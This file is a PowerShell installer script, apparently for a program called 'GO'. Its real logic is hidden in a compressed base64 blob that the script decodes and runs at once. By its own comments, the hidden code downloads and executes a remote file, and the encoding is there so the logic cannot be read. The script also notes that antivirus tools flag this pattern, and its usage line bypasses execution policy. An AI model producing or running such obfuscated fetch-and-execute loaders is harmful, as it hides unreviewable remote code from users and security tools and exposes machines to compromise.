<#
    GO-enc.ps1 - the GO installer, stored compressed and base64 encoded.

    Obfuscation, not encryption: a script that decrypts itself must carry its key.
    What this buys is that the logic cannot be read by opening the file in Notepad.

    Warning: encoded PowerShell that downloads and executes a remote file is the
    pattern AMSI / Defender / EDR treat as malware. The plain GO.ps1 is less
    likely to be blocked.

    Usage:  powershell -NoProfile -ExecutionPolicy Bypass -File GO-enc.ps1
            powershell -NoProfile -ExecutionPolicy Bypass -File GO-enc.ps1 -GameOnly
#>
param([switch]$GameOnly)

$ErrorActionPreference = 'Stop'
$env:GOSELF = $MyInvocation.MyCommand.Path

$blob = @'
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
f8qCIF8Vh3jMqQ/wE=
'@

$raw  = [Convert]::FromBase64String(($blob -replace '\s', ''))
$mem  = New-Object System.IO.MemoryStream
$mem.Write($raw, 0, $raw.Length)
$mem.Position = 0
$infl = New-Object System.IO.Compression.DeflateStream($mem, [IO.Compression.CompressionMode]::Decompress)
$sr   = New-Object System.IO.StreamReader($infl, [Text.Encoding]::UTF8)
$code = $sr.ReadToEnd()
$sr.Close(); $infl.Close(); $mem.Close()

$sb = [scriptblock]::Create($code)
if ($GameOnly) { & $sb -GameOnly } else { & $sb }